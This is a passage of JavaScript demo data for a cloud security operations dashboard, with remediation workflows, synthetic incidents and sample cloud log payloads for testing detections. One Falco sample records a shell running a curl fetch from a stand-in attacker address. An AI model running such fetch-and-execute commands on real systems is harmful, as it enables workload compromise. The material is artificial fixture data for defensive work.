  dev: [1, 0, 'Developer account', 'Password matches the leak'],
  web2: [1, 1, 'portal-web-02', 'Public, exploited CVE'],
  web1: [1, 2, 'portal-web-01', 'Public, unknown flaw'],
  admin: [2, 0, 'Administrator role', 'Granted, never used'],
  approle: [2, 1.5, 'Application role', 'Used by portal workloads'],
  db: [3, 0.5, 'portal-db', 'Customer records'],
  s3: [3, 2, 'Storage buckets', 'Reports and exports'],
};

export const FIX = {
  'F-1031': {
    type: 'Vendor patch', tool: 'AWS Systems Manager Patch Manager', rollback: 'Snapshot taken first; the previous package version is reinstalled.',
    stages: [
      { name: 'Identify', detail: 'Trivy scan matched to CISA KEV and EPSS', done: () => true },
      { name: 'Plan', detail: 'Patch version pinned, maintenance window chosen', done: (S) => !!S.requested['A-1'] },
      { name: 'Test', detail: 'Applied to the staging copy; health checks pass', done: (S) => !!S.requested['A-1'] },
      { name: 'Approve', detail: 'Named approver for a production change', ap: ['A-1'], done: (S) => S.decided['A-1'] === 'approved' },
      { name: 'Deploy', detail: 'Rolled out to portal-web-02', done: (S) => S.decided['A-1'] === 'approved' },
      { name: 'Verify', detail: 'Version check and a fresh scan', done: () => false },
    ],
  },
  'F-1019': {
    type: 'Dependency upgrade', tool: 'GitHub pull request and CI', rollback: 'Revert the pull request.',
    stages: [
      { name: 'Identify', detail: 'Dependabot alert on the portal repository', done: () => true },
      { name: 'Plan', detail: 'Upgrade pull request drafted', done: () => true },
      { name: 'Test', detail: 'CI run on the pull request', done: () => false },
      { name: 'Approve', detail: 'Code review by the repository owner', done: () => false },
      { name: 'Deploy', detail: 'Merge and release', done: () => false },
      { name: 'Verify', detail: 'Dependency scan is clean', done: () => false },
    ],
  },
  'F-1037': {
    type: 'Compensating control', tool: 'Mail gateway block list', rollback: 'Remove the block rule.',
    stages: [
      { name: 'Identify', detail: 'Lookalike domain seen in threat intelligence', done: () => true },
      { name: 'Plan', detail: 'Block rule and staff warning drafted', done: () => true },
      { name: 'Deploy', detail: 'Block the domain at the mail gateway', done: () => false },
      { name: 'Verify', detail: 'A test message from the domain is rejected', done: () => false },
    ],
  },
  'F-1039': {
    type: 'Access and network change', tool: 'Entra ID, AWS IAM and security groups', rollback: 'Role and security group rule are restored from the recorded previous state.',
    stages: [
      { name: 'Identify', detail: 'Attack path found across three weak signals', done: () => true },
      { name: 'Contain', detail: 'Leaked credential reset under policy', done: (S) => S.audit.some((a) => a.what.startsWith('Reset the leaked')) },
      { name: 'Plan', detail: 'Role removal and subnet restriction prepared', done: (S) => !!S.requested['A-2'] },
      { name: 'Approve', detail: 'Two production changes need a named approver', ap: ['A-2', 'A-3'], done: (S) => S.decided['A-2'] === 'approved' && S.decided['A-3'] === 'approved' },
      { name: 'Deploy', detail: 'Role removed; database limited to the application subnet', done: (S) => S.decided['A-2'] === 'approved' && S.decided['A-3'] === 'approved' },
      { name: 'Verify', detail: 'Path no longer exists in the security graph', done: () => false },
    ],
  },
  'F-1028': {
    type: 'No fix chosen yet', tool: 'Investigation and Hunting Agent', rollback: 'Not applicable until a fix is chosen.',
    stages: [
      { name: 'Identify', detail: 'Baseline drift on the ci-deploy service account', done: () => true },
      { name: 'Investigate', detail: 'Checking related identity and network activity', done: () => false },
      { name: 'Decide', detail: 'Fix, or record as expected behaviour', done: () => false },
    ],
  },
  'F-1042': {
    type: 'Virtual patch, then rebuild', tool: 'WAF, security groups and the image pipeline', rollback: 'Isolation and the block rule can be lifted in one step.',
    note: 'No vendor patch exists for this flaw. The WAF rule stays in place until one does.',
    stages: [
      { name: 'Identify', detail: 'Runtime alert and decoy touch; no CVE exists', done: () => true },
      { name: 'Contain', detail: 'Address blocked, workload isolated, session revoked', ap: ['A-5'], done: (S) => S.contained },
      { name: 'Virtual patch', detail: 'WAF rule on the affected endpoint', done: (S) => S.contained },
      { name: 'Approve', detail: 'Analyst confirms the incident and the rebuild', ap: ['A-4'], done: (S) => S.decided['A-4'] === 'approved' },
      { name: 'Rebuild', detail: 'portal-web-01 replaced from a clean image', done: (S) => S.decided['A-4'] === 'approved' },
      { name: 'Verify', detail: 'No outbound traffic; clean runtime baseline', done: () => false },
    ],
  },
  'F-1025': {
    type: 'Configuration change', tool: 'AWS S3 public access block', rollback: 'Restore the previous bucket policy.',
    stages: [
      { name: 'Identify', detail: 'AWS Config flagged public read access', done: () => true },
      { name: 'Approve', detail: 'Approved by an analyst', done: () => true },
      { name: 'Deploy', detail: 'Public access blocked', done: () => true },
      { name: 'Verify', detail: 'Fresh check confirms the bucket is private', done: () => true },
    ],
  },
  'F-1011': {
    type: 'Access removal', tool: 'Entra ID', rollback: 'Re-enable the account.',
    stages: [
      { name: 'Identify', detail: 'Dormant administrator account found', done: () => true },
      { name: 'Approve', detail: 'Approved by an analyst', done: () => true },
      { name: 'Deploy', detail: 'Account disabled', done: () => true },
      { name: 'Verify', detail: 'Sign-in attempt is refused', done: () => true },
    ],
  },
};

export const OB_SRC = {
  aws: [
    ['CloudTrail', 'API activity in every region', 1],
    ['GuardDuty', 'Threat findings from AWS', 1],
    ['AWS Config', 'Configuration changes', 1],
    ['VPC Flow Logs', 'Network connections', 1],
    ['Security Hub', 'Findings from other AWS services', 0],
    ['EKS audit logs', 'Kubernetes API activity', 0],
  ],
  azure: [
    ['Activity logs', 'Control-plane changes', 1],
    ['Entra ID sign-in and audit logs', 'Identity activity', 1],
    ['Defender for Cloud', 'Threat and posture findings', 1],
    ['NSG flow logs', 'Network connections', 1],
    ['Key Vault logs', 'Secret access', 0],
    ['AKS audit logs', 'Kubernetes API activity', 0],
  ],
};

export const OB_PERM = {
  aws: {
    read: [
      ['SecurityAudit', 'AWS managed policy. Reads configuration and security settings.'],
      ['ViewOnlyAccess', 'AWS managed policy. Lists resources without reading their data.'],
      ['Log bucket read', 'Reads the CloudTrail and flow log buckets only.'],
    ],
    resp: ['Attach a quarantine security group to an instance', 'Revoke active sessions for a role', 'Deactivate an access key', 'Re-enable the public access block on a bucket'],
  },
  azure: {
    read: [
      ['Reader', 'Built-in role. Lists resources and their configuration.'],
      ['Security Reader', 'Built-in role. Reads Defender for Cloud findings and policies.'],
      ['Log Analytics Reader', 'Reads the workspace the logs are sent to.'],
    ],
    resp: ['Add a deny rule to a network security group', 'Revoke sign-in sessions for a user', 'Disable a service principal', 'Turn off public access on a storage account'],
  },
};

export const TENANTS = [
  ['t1', 'Meridian Bank (demo)'],
  ['t2', 'Asteria Retail (demo)'],
  ['live', 'Live backend'],
];

export const INC_NOW = Date.UTC(2026, 11, 16, 12, 0);
export const MIN_MS = 60000;
export const DAY_MS = 86400000;
export const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];

export function fmtT(ts, short) {
  const d = new Date(ts);
  const p = (n) => String(n).padStart(2, '0');
  return `${p(d.getUTCDate())} ${MON[d.getUTCMonth()]}${short ? '' : `, ${p(d.getUTCHours())}:${p(d.getUTCMinutes())}`}`;
}

export function fmtDur(m) {
  return m < 1 ? 'under 1 min' : m < 90 ? Math.round(m) + ' min' : m < 2880 ? (m / 60).toFixed(1) + ' h' : (m / 1440).toFixed(1) + ' days';
}

export const INC = (() => {
  let s = 20261216;
  const R = () => {
    s = (s + 0x6D2B79F5) | 0;
    let t = Math.imul(s ^ (s >>> 15), 1 | s);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  const pick = (a) => a[Math.floor(R() * a.length)];
  const ri = (a, b) => a + Math.floor(R() * (b - a + 1));
  const lg = (a, b) => a * Math.pow(b / a, R());
  const wpick = (w) => {
    let x = R() * w.reduce((p, c) => p + c, 0);
    for (let i = 0; i < w.length; i++) if ((x -= w[i]) < 0) return i;
    return w.length - 1;
  };
  const pad = (n, l) => String(n).padStart(l, '0');
  const SUR = ['menon', 'iyer', 'sharma', 'reddy', 'khan', 'fernandes', 'okafor', 'nguyen', 'kowalski', 'silva', 'tanaka', 'haddad', 'murphy', 'larsen', 'petrov', 'garcia', 'cohen', 'banerjee', 'nair', 'osei', 'lindqvist', 'moreau', 'kim', 'ali', 'rossi', 'walker', 'pillai', 'desai', 'schmidt', 'ortiz'];
  const USERS = Array.from({ length: 140 }, () => 'abcdefghjklmnprstv'[ri(0, 17)] + '.' + pick(SUR));
  const HOSTS = Array.from({ length: 64 }, () => pick(['payments-api', 'portal-web', 'orders-svc', 'auth-gateway', 'billing-worker', 'search-indexer', 'notify-svc', 'reports-batch', 'inventory-api', 'etl-runner', 'k8s-node', 'bastion', 'jenkins-agent', 'vpn-gw', 'pricing-svc', 'ledger-api']) + '-' + pick(['prod', 'prod', 'prod', 'stg', 'dev', 'test']) + '-' + pad(ri(1, 14), 2));
  const EPS = Array.from({ length: 90 }, () => 'LT-' + pick(['BLR', 'HYD', 'PUN', 'CHN', 'LON', 'NYC', 'SGP', 'AMS']) + '-' + pad(ri(100, 9899), 4));
  const SVC = ['svc-ci-deploy', 'svc-backup', 'svc-etl', 'svc-monitoring', 'svc-terraform', 'svc-argo', 'svc-dataexport', 'svc-reporting'];
  const BUCKETS = ['fin-reports-archive', 'customer-exports', 'ml-training-data', 'app-logs-central', 'static-assets-web', 'hr-documents', 'db-backups-nightly', 'partner-dropbox'];
  const REPOS = ['customer-portal', 'payments-core', 'infra-terraform', 'mobile-app', 'data-pipelines', 'internal-tools', 'pricing-engine', 'auth-service'];
  const DBS = ['portal-db', 'orders-db', 'analytics-warehouse', 'billing-db', 'ledger-db', 'crm-replica'];
  const ACCT = ['AWS production account', 'AWS production account', 'AWS shared-services account', 'AWS sandbox account', 'Azure production subscription', 'Azure corporate subscription'];
  const REGION = ['ap-south-1', 'ap-south-1', 'eu-west-1', 'us-east-1', 'ap-southeast-1'];
  const COUNTRY = ['Russia', 'Vietnam', 'Brazil', 'Netherlands', 'United States', 'Nigeria', 'Romania', 'Indonesia', 'China', 'Germany', 'Ukraine', 'Turkey'];
  const CVES = [['CVE-2024-6387', 'OpenSSH'], ['CVE-2021-44228', 'Log4j'], ['CVE-2023-22515', 'Confluence'], ['CVE-2023-4966', 'NetScaler'], ['CVE-2023-34362', 'MOVEit Transfer'], ['CVE-2024-3094', 'xz utils']];
  const ANALYSTS = ['Priya Raman', 'Daniel Okoye', 'Mei Tanaka', 'Lucas Moreau', 'Sara Haddad', 'Arjun Nair'];
  const ent = () => {
    const cve = pick(CVES);
    return {
      host: pick(HOSTS), user: pick(USERS), svc: pick(SVC), bucket: pick(BUCKETS), repo: pick(REPOS), db: pick(DBS), ep: pick(EPS), acct: pick(ACCT), region: pick(REGION),
      ip: pick(['198.51.100.', '203.0.113.', '192.0.2.']) + ri(2, 254), country: pick(COUNTRY), port: pick([22, 3389, 5432, 3306, 6379, 9200]), n: ri(12, 480), gb: lg(2, 180).toFixed(1), cve: cve[0], prod: cve[1],
      dom: pick(['cdn-update', 'secure-login', 'files-sync', 'api-metrics', 'static-cache']) + ri(10, 99) + pick(['.top', '.xyz', '.click', '.info', '.site']),
    };
  };
  const SC = [
    ['Identity', 7, [0, 2, 6, 4], [2, 1, 7], 'Entra ID sign-in logs', ['T1110.003', 'Password spraying', 'Credential access'], (e) => `Password spray against ${e.n} accounts from ${e.ip}`, (e) => `${e.n} accounts received one or two failed sign-ins each from ${e.ip} (${e.country}) inside ten minutes. ${e.user} was among the targets.`, (e) => `${e.n} user accounts`, ['Blocked the source address at the identity provider', 'Forced a password reset for accounts with a successful sign-in', 'Revoked active sessions for the affected accounts'], 'No successful sign-in followed. The address was already on the block list.'],
    ['Identity', 8, [0, 1, 5, 6], [1, 3, 6], 'Entra ID Protection', ['T1078', 'Valid accounts', 'Initial access'], (e) => `Impossible travel sign-in for ${e.user}`, (e) => `${e.user} signed in from India and then from ${e.country} 38 minutes apart. The second sign-in used a new device.`, (e) => e.user, ['Revoked all sessions for the account', 'Required multi-factor re-registration', 'Reset the password'], 'The second address belongs to the corporate VPN exit in that country.'],
    ['Identity', 4, [0, 3, 5, 2], [3, 1, 4], 'Entra ID sign-in logs', ['T1621', 'Multi-factor authentication request generation', 'Credential access'], (e) => `Repeated MFA prompts denied by ${e.user}`, (e) => `${e.user} denied ${ri(6, 31)} push prompts in ${ri(4, 20)} minutes. The sign-in attempts came from ${e.ip} (${e.country}).`, (e) => e.user, ['Blocked the source address', 'Reset the password and revoked sessions', 'Switched the account to number matching'], 'The user was setting up a new phone and confirmed the prompts.'],
    ['Identity', 3, [0, 2, 5, 3], [3, 2, 3], 'Entra ID sign-in logs', ['T1090.003', 'Multi-hop proxy', 'Command and control'], (e) => `Sign-in to ${e.user} from an anonymising network`, (e) => `A successful sign-in for ${e.user} came from a known Tor exit node (${e.ip}). The account has no history of using anonymisers.`, (e) => e.user, ['Revoked the session', 'Reset the password', 'Added a conditional access block for anonymising networks'], 'The account belongs to the security research team, which is exempt.'],
    ['Identity', 2, [1, 4, 4, 1], [3, 5, 1], 'Entra ID audit log', ['T1098.003', 'Additional cloud roles', 'Persistence'], (e) => `Global administrator role assigned to ${e.user}`, (e) => `${e.user} was added to the Global Administrator role outside a change window. The assignment was made by ${e.svc}.`, (e) => e.user, ['Removed the role assignment', 'Revoked sessions for the assigning account', 'Opened a review of the last 30 days of role changes'], 'The assignment matches an approved privileged access request.'],
    ['Cloud', 5, [1, 4, 5, 1], [4, 3, 2], 'AWS Config', ['T1530', 'Data from cloud storage', 'Collection'], (e) => `Bucket ${e.bucket} made publicly readable`, (e) => `The bucket policy on ${e.bucket} was changed to allow anonymous read. The change was made by ${e.svc} in the ${e.acct}.`, (e) => `${e.bucket} (${e.acct})`, ['Re-enabled the public access block', 'Restored the previous bucket policy', 'Checked access logs for anonymous reads'], 'The bucket only holds public website assets.'],
    ['Cloud', 7, [0, 3, 6, 2], [3, 3, 4], 'AWS Config', ['T1562.007', 'Disable or modify cloud firewall', 'Defence evasion'], (e) => `Security group opened port ${e.port} to the internet on ${e.host}`, (e) => `An inbound rule allowing 0.0.0.0/0 on port ${e.port} was added to the security group for ${e.host} in ${e.region}.`, (e) => `${e.host} (${e.region})`, ['Removed the open inbound rule', 'Restricted the port to the application subnet', 'Checked flow logs for connections during exposure'], 'The rule was added and removed inside an approved maintenance window.'],
    ['Cloud', 1, [2, 5, 2, 0], [5, 3, 1], 'AWS CloudTrail', ['T1562.008', 'Disable or modify cloud logs', 'Defence evasion'], (e) => `CloudTrail logging stopped in the ${e.acct}`, (e) => `StopLogging was called on the organisation trail by ${e.svc} from ${e.ip}. No change request covers this action.`, (e) => e.acct, ['Restarted the trail', 'Revoked the session that stopped logging', 'Rotated the access key for the calling identity'], 'Logging was paused by the platform team during a trail migration.'],
    ['Cloud', 4, [0, 4, 5, 2], [3, 2, 4], 'AWS GuardDuty', ['T1078.004', 'Cloud accounts', 'Initial access'], (e) => `Access key for ${e.svc} used from an unfamiliar network`, (e) => `The access key for ${e.svc} made API calls from ${e.ip} (${e.country}), a hosting provider never seen for this identity.`, (e) => `${e.svc} (${e.acct})`, ['Deactivated the access key', 'Issued a new key through the secrets manager', 'Reviewed API calls made from the unfamiliar network'], 'The address is a new build runner that was not yet in the allow list.'],
    ['Cloud', 3, [1, 5, 3, 1], [5, 1, 3], 'AWS GuardDuty', ['T1071.001', 'Web protocols', 'Command and control'], (e) => `${e.host} is communicating with a known command-and-control address`, (e) => `${e.host} opened repeated HTTPS connections to ${e.ip}, which threat intelligence lists as command-and-control infrastructure.`, (e) => `${e.host} (${e.region})`, ['Isolated the instance with a quarantine security group', 'Blocked the address at the egress firewall', 'Took a disk snapshot for analysis'], 'The address was recently reassigned to a content delivery network.'],
    ['Cloud', 2, [0, 4, 5, 1], [3, 4, 2], 'Azure activity logs', ['T1555.006', 'Cloud secrets management stores', 'Credential access'], (e) => `Key Vault secrets enumerated by ${e.svc}`, (e) => `${e.svc} listed and read ${ri(18, 140)} secrets from a production Key Vault in ${ri(2, 9)} minutes. It normally reads three.`, (e) => `Production Key Vault (${e.acct})`, ['Disabled the service principal', 'Rotated the secrets that were read', 'Restricted the vault access policy'], 'A deployment pipeline was re-run after a failed release.'],
    ['Workload', 3, [2, 5, 3, 0], [5, 2, 2], 'Falco', ['T1059.004', 'Unix shell', 'Execution'], (e) => `Web process on ${e.host} started a shell`, (e) => `The application process on ${e.host} started /bin/sh and ran curl against ${e.dom}. Neither is in the workload baseline.`, (e) => e.host, ['Isolated the workload', 'Blocked the destination domain', 'Rebuilt the workload from a clean image'], 'A developer attached a debug shell through the approved break-glass path.'],
    ['Workload', 9, [0, 2, 5, 6], [1, 1, 9], 'WAF logs', ['T1190', 'Exploit public-facing application', 'Initial access'], (e) => `Exploit attempts for ${e.cve} against ${e.host}`, (e) => `${e.n} requests matching the ${e.prod} exploit pattern (${e.cve}) reached ${e.host} from ${e.ip}. The WAF blocked them.`, (e) => e.host, ['Blocked the source address', 'Confirmed the service is patched', 'Added a virtual patch rule for the pattern'], 'The target does not run the affected software. All requests were blocked.'],
    ['Code', 6, [0, 3, 6, 2], [5, 1, 4], 'GitHub secret scanning', ['T1552.001', 'Credentials in files', 'Credential access'], (e) => `Secret committed to ${e.repo} by ${e.user}`, (e) => `A cloud access key was pushed to ${e.repo} in a configuration file. The repository is visible to ${ri(40, 900)} members.`, (e) => `${e.repo} repository`, ['Revoked the exposed key', 'Issued a replacement through the secrets manager', 'Removed the secret from history'], 'The value is a placeholder from the documentation example.'],
    ['Email', 10, [0, 2, 6, 5], [4, 1, 5], 'Mail gateway', ['T1566.002', 'Spearphishing link', 'Initial access'], (e) => `Credential-harvesting email reported by ${e.user}`, (e) => `${e.user} reported a message with a sign-in link to ${e.dom}. ${ri(2, 46)} other staff received the same message.`, (e) => `${e.user} and other recipients`, ['Removed the message from all mailboxes', 'Blocked the sender and the domain', 'Reset credentials for users who clicked'], 'The message was a simulated phishing test from the awareness programme.'],
    ['Endpoint', 9, [0, 1, 5, 7], [3, 0, 7], 'Endpoint detection', ['T1204.002', 'Malicious file', 'Execution'], (e) => `Malware blocked on ${e.ep}`, (e) => `A downloaded file run by ${e.user} was quarantined on ${e.ep} before it executed. The file came from a file-sharing link.`, (e) => `${e.ep} (${e.user})`, ['Confirmed the quarantine', 'Scanned the device', 'Blocked the download address'], 'The file is a signed installer flagged by a heuristic rule.'],
    ['Network', 7, [0, 1, 4, 8], [1, 3, 8], 'VPC Flow Logs', ['T1046', 'Network service discovery', 'Discovery'], (e) => `Port scan from ${e.host} across the application subnet`, (e) => `${e.host} attempted connections to ${ri(200, 4000)} address and port pairs in five minutes.`, (e) => e.host, ['Isolated the host', 'Reviewed running processes', 'Checked for credentials stored on the host'], 'The host is the authorised vulnerability scanner.'],
    ['Deception', 2, [2, 6, 1, 0], [8, 1, 1], 'Deception sensor', ['T1552.001', 'Credentials in files', 'Credential access'], (e) => `Decoy credential used from ${e.host}`, (e) => `A decoy administrator credential planted in configuration was used from ${e.host}. No legitimate process has a reason to read it.`, (e) => e.host, ['Isolated the host', 'Revoked the workload role session', 'Opened a full investigation case'], 'A configuration audit script read every credential file.'],
    ['Data', 3, [1, 4, 4, 1], [3, 4, 2], 'Database audit log', ['T1213', 'Data from information repositories', 'Collection'], (e) => `Bulk export from ${e.db} by ${e.user}`, (e) => `${e.user} exported ${ri(40, 900)} thousand rows from ${e.db}, including the customer table. The user normally reads fewer than 500 rows a day.`, (e) => `${e.db} (${e.user})`, ['Suspended database access for the user', 'Preserved the query log', 'Notified the data owner'], 'The export was requested by finance for the quarterly audit.'],
  ];
  const W = SC.map((x) => x[1]);
  const SEV = ['Critical', 'High', 'Medium', 'Low'];
  const DISP = ['True positive', 'Benign, expected activity', 'False positive'];
  const userCat = { Identity: 1, Email: 1, Endpoint: 1, Code: 1, Data: 1 };
  const HRS = [1, 1, 1, 1, 2, 3, 5, 8, 11, 13, 13, 11, 9, 11, 12, 11, 9, 7, 5, 4, 3, 2, 2, 1];
  const dayW = Array.from({ length: 90 }, (_, d) => {
    const dow = new Date(INC_NOW - (89 - d) * DAY_MS).getUTCDay();
    return (dow === 0 || dow === 6 ? 0.42 : 1) * (0.8 + (0.4 * d) / 89);
  });
  const startOfDay = (d) => Math.floor((INC_NOW - (89 - d) * DAY_MS) / DAY_MS) * DAY_MS;
  const out = [];
  const make = (k, ts, e) => {
    const x = SC[k];
    e = e || ent();
    if (ts > INC_NOW) ts = INC_NOW - ri(2, 700) * MIN_MS;
    const disp = wpick(x[3]);
    let sev = wpick(x[2]);
    if (disp === 2 && sev === 0) sev = 1;
    if (disp !== 0 && sev < 2 && R() < 0.5) sev++;
    const tp = disp === 0;
    const person = tp ? sev < 2 || R() < 0.35 : R() < 0.12;
    const tTriage = ts + lg(0.4, 3) * MIN_MS;
    const tContain = tp ? ts + [lg(2, 12), lg(4, 45), lg(15, 240), lg(45, 900)][sev] * MIN_MS : null;
    const tClose = tp
      ? tContain + [lg(6, 72), lg(4, 60), lg(3, 96), lg(2, 72)][sev] * 3600000
      : tTriage + (disp === 2 ? lg(1, 18) : lg(8, 120)) * MIN_MS * (person ? 6 : 1);
    const status = INC_NOW < tTriage ? 'New' : tp && INC_NOW < tContain ? 'Investigating' : INC_NOW < tClose ? (tp ? (person && R() < 0.45 ? 'Waiting for approval' : 'Contained') : 'Investigating') : 'Closed';
    out.push({
      ts, sev: SEV[sev], cat: x[0], src: x[4], tech: x[5], title: x[6](e), summary: x[7](e), asset: x[8](e), actions: tp ? x[9] : [], status, tTriage, tContain, tClose,
      disp: status === 'New' || (!tp && status !== 'Closed') ? 'Not yet assessed' : DISP[disp],
      reason: tp ? 'Confirmed malicious or unsafe. ' + (status === 'Closed' ? 'Contained, fixed and verified.' : 'Response is in progress.') : x[10],
      analyst: person ? pick(ANALYSTS) : '',
      handled: person ? (tp ? 'Agents contained, analyst approved' : 'Analyst review') : tp ? 'Agents, pre-approved by policy' : 'Closed by agents',
    });
  };
  for (let i = 0; i < 4; i++) make(wpick(W), INC_NOW - ri(15, 110) * 1000);
  for (let i = 0; i < 7; i++) make(wpick(W), INC_NOW - ri(3, 30) * MIN_MS);
  for (let i = 0; i < 904; i++) {
    const k = wpick(W);
    const d = wpick(dayW);
    make(k, startOfDay(d) + (userCat[SC[k][0]] ? wpick(HRS) : ri(0, 23)) * 3600000 + ri(0, 3599) * 1000);
  }
  [[21, 0, 35, 150], [48, 7, 28, 200], [77, 13, 22, 90]].forEach((c) => {
    const e = ent();
    const t0 = startOfDay(c[0]) + ri(7, 15) * 3600000;
    for (let i = 0; i < c[2]; i++) {
      const e2 = ent();
      e2.ip = e.ip.replace(/\d+$/, ri(2, 254));
      e2.country = e.country;
      e2.dom = e.dom;
      e2.cve = e.cve;
      e2.prod = e.prod;
      make(c[1], t0 + ri(0, c[3] * 60) * 1000, e2);
    }
  });
  out.sort((a, b) => a.ts - b.ts).forEach((o, i) => {
    o.id = 'INC-' + (48211 + i);
    o.tn = (Math.imul(+o.id.slice(4), 2654435761) >>> 0) % 100 < 61 ? 't1' : 't2';
    o.hay = (o.id + ' ' + o.title + ' ' + o.asset + ' ' + o.src + ' ' + o.tech[0] + ' ' + o.tech[1] + ' ' + o.cat + ' ' + o.analyst).toLowerCase();
  });
  return out.reverse();
})();

export const INC_CATS = [...new Set(INC.map((i) => i.cat))].sort();

export const INITIAL_OB_ACCOUNTS = [
  { prov: 'aws', name: 'AWS production account', id: '111122223333', env: 'Production', sources: 5, assets: 412, resp: true, since: '12 Aug 2026', tn: 't1' },
  { prov: 'aws', name: 'AWS shared-services account', id: '444455556666', env: 'Production', sources: 4, assets: 96, resp: true, since: '12 Aug 2026', tn: 't1' },
  { prov: 'aws', name: 'AWS sandbox account', id: '777788889999', env: 'Test', sources: 4, assets: 58, resp: false, since: '03 Sep 2026', tn: 't2' },
  { prov: 'azure', name: 'Azure production subscription', id: '0a1b2c3d-1111-4222-8333-444455556666', env: 'Production', sources: 5, assets: 237, resp: true, since: '19 Aug 2026', tn: 't1' },
  { prov: 'azure', name: 'Azure corporate subscription', id: '0a1b2c3d-7777-4888-9999-aaaabbbbcccc', env: 'Production', sources: 4, assets: 143, resp: false, since: '19 Aug 2026', tn: 't2' },
];

export const CLOUD_LOG_PRESETS = [
  {
    id: 'cloudtrail-burst',
    label: 'AWS CloudTrail: Trail Tampering + Key Creation',
    desc: 'Simulates an attacker calling StopLogging and CreateAccessKey from an external IP',
    payload: {
      Records: [
        {
          eventTime: new Date().toISOString(),
          eventSource: 'cloudtrail.amazonaws.com',
          eventName: 'StopLogging',
          awsRegion: 'us-east-1',
          sourceIPAddress: '198.51.100.44',
          recipientAccountId: '111122223333',
          userIdentity: { type: 'IAMUser', userName: 'svc-ci-deploy', accountId: '111122223333' },
          requestParameters: { name: 'org-master-trail' },
        },
        {
          eventTime: new Date().toISOString(),
          eventSource: 'iam.amazonaws.com',
          eventName: 'CreateAccessKey',
          awsRegion: 'us-east-1',
          sourceIPAddress: '198.51.100.44',
          recipientAccountId: '111122223333',
          userIdentity: { type: 'IAMUser', userName: 'svc-ci-deploy', accountId: '111122223333' },
          requestParameters: { userName: 'svc-ci-deploy' },
        },
      ],
    },
  },
  {
    id: 'guardduty-c2',
    label: 'AWS GuardDuty + Falco: Workload Compromise',
    desc: 'Correlates a GuardDuty C2 finding with a Falco shell spawn on the same EC2 instance',
    payload: [
      {
        SchemaVersion: '2.0',
        AccountId: '111122223333',
        Region: 'ap-south-1',
        Id: 'gd-9941a',
        Type: 'Backdoor:EC2/C&CActivity.B!DNS',
        Severity: 8.5,
        Title: 'EC2 instance i-0a94f2c1 is querying a known C2 domain',
        Description: 'GuardDuty observed DNS queries to a command-and-control server.',
        Resource: { InstanceDetails: { InstanceId: 'portal-web-01' } },
        Service: { Action: { NetworkConnectionAction: { RemoteIpDetails: { IpAddressV4: '203.0.113.47', Country: { CountryName: 'Netherlands' } } } } },
      },
      {
        rule: 'Terminal shell in container',
        priority: 'Critical',
        hostname: 'portal-web-01',
        output: 'A shell /bin/sh was spawned by java inside portal-web-01',
        output_fields: { 'user.name': 'portal', 'fd.rip': '203.0.113.47', 'proc.cmdline': '/bin/sh -c curl https://203.0.113.47/a' },
      },
    ],
  },
  {
    id: 'azure-entra',
    label: 'Azure Entra ID + Defender: Role Escalation',
    desc: 'Simulates an impossible-travel Entra ID sign-in followed by a Defender alert',
    payload: [
      {
        operationName: 'Sign-in activity',
        userPrincipalName: 'priya.raman@meridian.example',
        ipAddress: '192.0.2.88',
        riskLevelDuringSignIn: 'high',
        location: { countryOrRegion: 'Romania' },
        appDisplayName: 'Azure Portal',
        tenantId: '0a1b2c3d-1111-4222-8333-444455556666',
      },
      {
        name: 'def-4481',
        subscriptionId: '0a1b2c3d-1111-4222-8333-444455556666',
        properties: {
          alertType: 'VM_SuspiciousPrivilegeEscalation',
          alertDisplayName: 'Suspicious Global Administrator role grant',
          description: 'Global Administrator role was assigned outside a change window.',
          severity: 'High',
          compromisedEntity: 'priya.raman@meridian.example',
        },
      },
    ],
  },
  {
    id: 'gcp-github',
    label: 'GCP Audit + GitHub Audit: Secret & IAM Exposure',
    desc: 'Correlates GitHub secret scanning / branch protection removal with GCP IAM changes',
    payload: [
      {
        action: 'protected_branch.destroy',
        actor: 'd.okoye',
        repo: 'customer-portal',
        actor_ip: '198.51.100.91',
        actor_location: { country_code: 'DE' },
        org: 'meridian-eng',
      },
      {
        severity: 'ERROR',
        protoPayload: {
          serviceName: 'iam.googleapis.com',
          methodName: 'SetIamPolicy',
          resourceName: 'projects/prod-core/serviceAccounts/deploy-sa',
          authenticationInfo: { principalEmail: 'd.okoye' },
          requestMetadata: { callerIp: '198.51.100.91' },
        },
        resource: { labels: { project_id: 'prod-core' } },
      },
    ],
  },
];

export const DEMO_DISCOVERY = {
  total_assets: 12,
  new_drift_count: 3,
  shadow_count: 2,
  orphan_count: 1,
  unsynced_count: 2,
  visibility_pct: 96,
  cmdb_accuracy_pct: 92,
  domains: [
    { id: 'it_infra', label: 'IT infrastructure', desc: 'Servers, endpoints, network devices, storage, virtual machines', count: 2 },
    { id: 'cloud_saas', label: 'Cloud & SaaS', desc: 'Multi-cloud resources, containers, serverless, SaaS & shadow IT', count: 2 },
    { id: 'easm', label: 'External attack surface', desc: 'Internet-facing domains, IPs, certs, exposed APIs, forgotten sites', count: 2 },
    { id: 'identities', label: 'Identities', desc: 'Human users, service accounts, privileged accounts, machine IDs', count: 2 },
    { id: 'ot_iot', label: 'OT / IoT', desc: 'Industrial controllers, IoT, medical & building systems (passive)', count: 1 },
    { id: 'ai_assets', label: 'AI assets', desc: 'AI models, AI agents, LLM endpoints, MCP servers, shadow AI use', count: 2 },
    { id: 'data_assets', label: 'Data assets', desc: 'Sensitive data stores classified by PII, PCI & IP', count: 1 },
    { id: 'code_supply', label: 'Code & supply chain', desc: 'Repositories, OSS components, SBOMs, CI/CD pipelines', count: 1 },
  ],
  methods: [
    { id: 'agent_based', label: 'Agent-based', desc: 'EDR, Falco & endpoint agents', count: 2 },
    { id: 'agentless', label: 'Agentless', desc: 'Cloud APIs, network scans & SaaS connectors', count: 3 },
    { id: 'passive', label: 'Passive traffic', desc: 'Zero-touch network traffic & OT/IoT sensors', count: 1 },
    { id: 'outside_in', label: 'Outside-in', desc: 'External DNS, IP & certificate transparency scans', count: 2 },
    { id: 'correlation', label: 'Correlation', desc: 'Deduplicated across CMDB, EDR, Cloud, IAM & vulns', count: 4 },
  ],
  assets: [
